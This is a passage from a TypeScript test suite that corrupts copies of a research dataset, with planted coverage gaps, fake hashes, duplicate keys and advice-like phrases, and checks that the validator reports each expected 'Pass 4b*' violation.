      writeJsonl('data/evolutionary-dynamics/niche-construction-equilibria.jsonl', eqRows)

      const findRows = readJsonl('data/synthesis/findings.jsonl')
      const p902Find = findRows.find((r) => r.step_id === 'P9.02')
      if (p902Find) {
        p902Find.headline_claim = `${String(p902Find.headline_claim ?? '')} dopamine hit framing.`
      }
      const p904Find = findRows.find((r) => r.step_id === 'P9.04')
      if (p904Find) {
        p904Find.headline_claim = `${String(p904Find.headline_claim ?? '')} alpha male framing.`
      }
      writeJsonl('data/synthesis/findings.jsonl', findRows)

      // M8b (Pass 4br Ring 3D milestone prose hygiene: pop-myth, Goldwater, advice, bash-$)
      const mileRows = readJsonl('data/observations/milestones.jsonl')
      const p9Mile = mileRows.find((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p9'))
      if (p9Mile) {
        p9Mile.title = `${String(p9Mile.title ?? '')} alpha male`
        p9Mile.summary = `${String(p9Mile.summary ?? '')} psychopath ${advicePhrase} .5B`
      }
      writeJsonl('data/observations/milestones.jsonl', mileRows)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bq P9.06 external probability band violation') &&
            e.message.includes('fcst-mc-45465-ow-cyber-2027') &&
            e.message.includes('invalid band')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bq P9.06 external cluster violation') &&
            e.location.includes('fcst-retro-p9-un-gdc-adoption-2024')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bq P9.06 external probability band violation') &&
            e.message.includes('fcst-mc-38597-us-gov-veto-2027') &&
            e.message.includes('continuous-CDF allowlisted')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bl anti-pop-science violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bl Goldwater-Rule violation') && e.location.includes('popular_myth_corrected')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bl non-investment-advice violation') &&
            e.location.includes('popular_myth_corrected')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4bl prose hygiene violation') && e.location.includes('popular_myth_corrected')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bm anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bn anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bo anti-pop-science violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'milestones' && e.message.includes('Pass 4br anti-pop-science violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'milestones' && e.message.includes('Pass 4br Goldwater-Rule violation'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'milestones' && e.message.includes('Pass 4br non-investment-advice violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'milestones' && e.message.includes('Pass 4br prose hygiene violation'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bs rejects P10.01 coverage, era boundary, caveat, duplicate, synthetic SHA, advice, and bleed violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bs-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) Drop all steam rows + truncate below 450
      const supply = readJsonl('data/software/supply-series.jsonl')
      const kept = supply.filter((r) => r.registry_source !== 'steam').slice(0, 400)
      // (b) era_class mismatch on 2025/2026 row
      const aiRow = kept.find((r) => typeof r.period === 'string' && Number(r.period.slice(0, 4)) >= 2023)
      if (aiRow) aiRow.era_class = 'pre_ai'
      // (c) short caveat & non-investment-advice violation + duplicate composite key
      const target = kept[0]
      if (target) {
        target.left_truncation_caveat = 'Short caveat >10 chars.'
        target.sampling_frame_notes = `${String(target.sampling_frame_notes ?? '')} This is a guaranteed return buy rating.`
        kept.push({ ...target, record_id: `${String(target.record_id)}-dup` })
      }
      writeJsonl('data/software/supply-series.jsonl', kept)

      // (d) unreferenced src-p1001-* source & synthetic JSON metadata SHA
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://example.org/p1001-unreferenced-test',
        source_kind: 'dataset',
        title: 'Synthetic Unreferenced Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1001-unreferenced-test',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1001-wrong-dir-digest',
        canonical_url: 'https://example.org/p1001-wrong-dir-digest',
        source_kind: 'dataset',
        title: 'Synthetic Wrong-Dir Digest Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'structured_digest_only',
        content_sha256: 'a'.repeat(64),
        local_path: 'content/sources/open-cards/wrong.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1001-non-perm-snapshot',
        canonical_url: 'https://example.org/p1001-non-perm-snapshot',
        source_kind: 'dataset',
        title: 'Synthetic Non-Permissive Snapshot Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: 'b'.repeat(64),
        local_path: 'content/sources/open-cards/non-perm.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (f) non-src-p1001-* bleed inside Finding #101
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1001Find = findings.find((r) => r.step_id === 'P10.01')
      if (p1001Find && Array.isArray(p1001Find.source_ids)) {
        p1001Find.source_ids = [...p1001Find.source_ids, 'src-p901-schultz-1997']
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs coverage violation: expected >= 450'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('missing required registry_source "steam"'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs era_class boundary violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs left_truncation_caveat violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs duplicate key violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bs zero-unreferenced src-p1001-* linkage violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bs storage_mode violation: "src-p1001-unreferenced-test"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bs storage_mode violation: "src-p1001-wrong-dir-digest"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes('storage_mode "full_markdown_snapshot" requires a permissive SPDX license')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bs Finding #101 isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bt rejects P10.02 coverage, era boundary, caveat, global duplicate, bare-root URL, synthetic SHA, advice, and bleed violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bt-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) Drop all cargo rows + truncate src-p1002-* below 260
      const supply = readJsonl('data/software/supply-series.jsonl')
      const p1001Rows = supply.filter((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p1001-'))
      const p1002Kept = supply
        .filter(
          (r) =>
            typeof r.source_id === 'string' && r.source_id.startsWith('src-p1002-') && r.registry_source !== 'cargo'
        )
        .slice(0, 200)
      // (b) era_class mismatch on 2025/2026 row
      const aiRow = p1002Kept.find((r) => typeof r.period === 'string' && Number(r.period.slice(0, 4)) >= 2023)
      if (aiRow) aiRow.era_class = 'pre_ai'
      // (c) short caveat, advice violation, and global duplicate colliding with a P10.01 row
      const target = p1002Kept[0]
      if (target) {
        target.left_truncation_caveat = 'Short caveat >10 chars.'
        target.sampling_frame_notes = `${String(target.sampling_frame_notes ?? '')} This is a strong buy price target.`
      }
      const p1001Sample = p1001Rows[0]
      if (p1001Sample) {
        p1002Kept.push({ ...p1001Sample, record_id: `${String(p1001Sample.record_id)}-p1002-collide` })
      }
      writeJsonl('data/software/supply-series.jsonl', [...p1001Rows, ...p1002Kept])

      // (d) bare-root URL with query string (pathname === '/') + synthetic SHA + unreferenced src-p1002-* source
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://pypi.org/?foo=1',
        source_kind: 'dataset',
        title: 'Synthetic Bare-Root Unreferenced Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1002-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (f) non-src-p1002-* bleed inside Finding #102
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1002Find = findings.find((r) => r.step_id === 'P10.02')
      if (p1002Find && Array.isArray(p1002Find.source_ids)) {
        p1002Find.source_ids = [...p1002Find.source_ids, 'src-p1001-wd-q7397-software']
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt coverage violation: expected >= 260'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bt coverage violation: missing required registry_source "cargo"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt era_class boundary violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt left_truncation_caveat violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt global duplicate key violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bt zero-unreferenced src-p1002-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bt Finding #102 isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bu rejects P10.03 coverage, survivorship bias, era/exit integrity, bare-root URL, synthetic SHA, advice, and bleed violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bu-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) Truncate desktop segment < 80 rows, remove failed_bankrupt & ai_era, skew active > 70% (< 30% terminal deaths)
      const cohort = readJsonl('data/software/product-cohort.jsonl')
      const desktopOnly = cohort.filter((r) => r.segment === 'desktop_creative_os_devtools')
      const otherSegs = cohort.filter((r) => r.segment !== 'desktop_creative_os_devtools')
      const kept = desktopOnly.filter((r) => r.lifecycle_status !== 'failed_bankrupt' && r.era_class !== 'ai_era')
      const activeOnly = kept.filter((r) => r.lifecycle_status === 'active').slice(0, 42)
      const fewDeaths = kept.filter((r) => r.lifecycle_status === 'sunset').slice(0, 5)
      const zombies = kept.filter((r) => r.lifecycle_status === 'zombie').slice(0, 2)
      const mutated = [...otherSegs, ...activeOnly, ...fewDeaths, ...zombies]

      // (b) era_class mismatch, missing exit year / short failure_mechanism on sunset & zombie, advice violation
      if (fewDeaths[0]) {
        fewDeaths[0].era_class = 'spanning'
        fewDeaths[0].failure_or_exit_year = null
        fewDeaths[0].failure_mechanism = 'Short exit note.'
      }
      if (fewDeaths[1]) {
        fewDeaths[1].era_class = 'spanning'
      }
      if (zombies[0]) {
        zombies[0].failure_mechanism = 'Short zombie note.'
      }
      if (activeOnly[0]) {
        activeOnly[0].name = `${String(activeOnly[0].name ?? '')} strong buy price target`
        activeOnly[0].vendor_org_id = null
      }
      writeJsonl('data/software/product-cohort.jsonl', mutated)

      // (c) bare-root URL (pathname === '/') + synthetic SHA + unreferenced src-p1003-* source
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://www.adobe.com/?test=1',
        source_kind: 'lab_blog',
        title: 'Synthetic Bare-Root Unreferenced P10.03 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1003-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (d) non-src-p1003-* bleed inside Finding #103
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1003Find = findings.find((r) => r.step_id === 'P10.03')
      if (p1003Find && Array.isArray(p1003Find.source_ids)) {
        p1003Find.source_ids = [...p1003Find.source_ids, 'src-p1001-wd-q7397-software']
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu coverage violation: expected >= 80'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bu coverage violation: missing required lifecycle_status "failed_bankrupt"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bu coverage violation: missing required era_class "ai_era"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bu anti-survivorship violation: terminal death share'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu vendor FK violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu era_class violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu exit integrity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bu zero-unreferenced src-p1003-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bu Finding #103 isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bv rejects P10.04 coverage, offline_perpetual fabrication, survivorship bias, era/exit integrity, bare-root URL, synthetic SHA, advice, and bleed violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bv-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      // (a) Truncate b2b_web_saas < 100 rows, drop failed_bankrupt & ai_era & ai_native_agent, skew active > 70%
      const cohort = readJsonl('data/software/product-cohort.jsonl')
      const desktopSeg = cohort.filter((r) => r.segment !== 'b2b_web_saas')
      const saasSeg = cohort.filter((r) => r.segment === 'b2b_web_saas')
      const kept = saasSeg.filter(
        (r) =>
          r.lifecycle_status !== 'failed_bankrupt' &&
          r.era_class !== 'ai_era' &&
          r.current_distribution_model !== 'ai_native_agent'
      )
      const activeOnly = kept.filter((r) => r.lifecycle_status === 'active').slice(0, 28)
      const fewDeaths = kept.filter((r) => r.lifecycle_status === 'sunset').slice(0, 5)
      const zombies = kept.filter((r) => r.lifecycle_status === 'zombie').slice(0, 2)
      const mutated = [...desktopSeg, ...activeOnly, ...fewDeaths, ...zombies]

      // (b) Fabricate offline_perpetual, wrong era_class, missing exit year / short failure_mechanism, advice violation
      if (activeOnly[0]) {
        activeOnly[0].ownership_revocability_tier = 'offline_perpetual'
        activeOnly[0].name = `${String(activeOnly[0].name ?? '')} strong buy price target`
        activeOnly[0].vendor_org_id = null
      }
      if (fewDeaths[0]) {
        fewDeaths[0].failure_or_exit_year = null
        fewDeaths[0].failure_mechanism = 'Short exit note.'
      }
      if (fewDeaths[1]) {
        fewDeaths[1].era_class = fewDeaths[1].era_class === 'pre_ai' ? 'spanning' : 'pre_ai'
      }
      if (zombies[0]) {
        zombies[0].failure_mechanism = 'Short zombie note.'
      }
      writeJsonl('data/software/product-cohort.jsonl', mutated)

      // (c) bare-root URL (pathname === '/') + synthetic SHA + unreferenced src-p1004-* source
      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://www.salesforce.com/?test=1',
        source_kind: 'lab_blog',
        title: 'Synthetic Bare-Root Unreferenced P10.04 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1004-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      // (d) non-src-p1004-* bleed inside Finding #104
      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1004Find = findings.find((r) => r.step_id === 'P10.04')
      if (p1004Find && Array.isArray(p1004Find.source_ids)) {
        p1004Find.source_ids = [...p1004Find.source_ids, 'src-p1003-sec-adobe']
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv coverage violation: expected >= 100'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bv coverage violation: missing required lifecycle_status "failed_bankrupt"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bv coverage violation: missing required era_class "ai_era"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bv coverage violation: missing required current_distribution_model "ai_native_agent"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv honest ownership coding violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bv anti-survivorship violation: terminal death share'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv vendor FK violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv era_class violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv exit integrity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bv zero-unreferenced src-p1004-* linkage violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bv Finding #104 isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bw rejects P10.05 coverage, cloud_revocable OSS fabrication, survivorship bias, era/exit integrity, bare-root URL, synthetic SHA, advice, and bleed violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bw-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const readJsonl = (rel: string): Record<string, unknown>[] =>
        readFileSync(join(tmp, rel), 'utf-8')
          .split('\n')
          .filter((l) => l.trim().length > 0)
          .map((l) => JSON.parse(l) as Record<string, unknown>)
      const writeJsonl = (rel: string, rows: readonly Record<string, unknown>[]): void => {
        writeFileSync(join(tmp, rel), `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      }

      const cohort = readJsonl('data/software/product-cohort.jsonl')
      const priorSegs = cohort.filter((r) => r.segment !== 'games_drm_storefronts' && r.segment !== 'oss_local_first')
      const gamesKeep = cohort
        .filter((r) => r.segment === 'games_drm_storefronts' && r.lifecycle_status !== 'failed_bankrupt')
        .filter((r) => r.era_class !== 'ai_era' && r.lifecycle_status !== 'sunset')
        .slice(0, 10)
      const gamesFewDeaths = cohort
        .filter((r) => r.segment === 'games_drm_storefronts' && r.lifecycle_status === 'sunset')
        .slice(0, 2)
      const ossKeep = cohort
        .filter((r) => r.segment === 'oss_local_first' && r.lifecycle_status === 'active')
        .slice(0, 8)
      const ossFewDeaths = cohort
        .filter((r) => r.segment === 'oss_local_first' && r.lifecycle_status === 'sunset')
        .slice(0, 1)

      if (gamesKeep[0]) {
        gamesKeep[0].vendor_org_id = null
        gamesKeep[0].name = `${String(gamesKeep[0].name ?? '')} strong buy price target`
      }
      if (gamesFewDeaths[0]) {
        gamesFewDeaths[0].failure_or_exit_year = null
        gamesFewDeaths[0].failure_mechanism = 'Short exit note.'
      }
      if (gamesFewDeaths[1]) {
        gamesFewDeaths[1].era_class = gamesFewDeaths[1].era_class === 'pre_ai' ? 'spanning' : 'pre_ai'
      }
      if (ossKeep[0]) {
        ossKeep[0].ownership_revocability_tier = 'cloud_revocable'
      }
      writeJsonl('data/software/product-cohort.jsonl', [
        ...priorSegs,
        ...gamesKeep,
        ...gamesFewDeaths,
        ...ossKeep,
        ...ossFewDeaths
      ])

      const sources = readJsonl('data/observations/sources.jsonl')
      const synthBase = {
        canonical_url: 'https://www.gog.com/?test=1',
        source_kind: 'lab_blog',
        title: 'Synthetic Bare-Root Unreferenced P10.05 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01'
      }
      const synthSha = createHash('sha256').update(JSON.stringify(synthBase)).digest('hex')
      sources.push({
        source_id: 'src-p1005-unreferenced-bare-root',
        ...synthBase,
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: synthSha,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1005-wrong-dir-digest',
        canonical_url: 'https://example.org/p1005-wrong-dir-digest',
        source_kind: 'lab_blog',
        title: 'Synthetic Wrong-Dir Digest P10.05 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'structured_digest_only',
        content_sha256: 'c'.repeat(64),
        local_path: 'content/sources/open-cards/wrong.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      sources.push({
        source_id: 'src-p1005-non-perm-snapshot',
        canonical_url: 'https://example.org/p1005-non-perm-snapshot',
        source_kind: 'lab_blog',
        title: 'Synthetic Non-Permissive Snapshot P10.05 Test Source',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-30T00:00:00Z',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: 'd'.repeat(64),
        local_path: 'content/sources/open-cards/non-perm.md',
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeJsonl('data/observations/sources.jsonl', sources)

      const findings = readJsonl('data/synthesis/findings.jsonl')
      const p1005Find = findings.find((r) => r.step_id === 'P10.05')
      if (p1005Find && Array.isArray(p1005Find.source_ids)) {
        p1005Find.source_ids = [...p1005Find.source_ids, 'src-p1004-sec-salesforce']
      }
      writeJsonl('data/synthesis/findings.jsonl', findings)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw total cohort range violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bw coverage violation: expected >= 35 games_drm_storefronts'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bw coverage violation: expected >= 35 oss_local_first'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bw coverage violation: segment "games_drm_storefronts" missing required lifecycle_status "failed_bankrupt"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw honest ownership coding violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bw anti-survivorship violation: games_drm_storefronts terminal death share')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bw anti-survivorship violation: oss_local_first terminal death share')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw vendor FK violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw era_class violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw exit integrity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw non-investment-advice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw bare-root URL violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw zero-synthetic-JSON-SHA guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bw zero-unreferenced src-p1005-* linkage violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bw storage_mode violation: "src-p1005-unreferenced-bare-root"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bw storage_mode violation: "src-p1005-wrong-dir-digest"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes('storage_mode "full_markdown_snapshot" requires a permissive SPDX license')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bw Finding #105 isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bx rejects P10.06 unreferenced source, companyfacts reservation, synthetic SHA, bare-root URL, cross-phase bleed, missing mechanism, advice phrase, and dossier violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bx-neg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
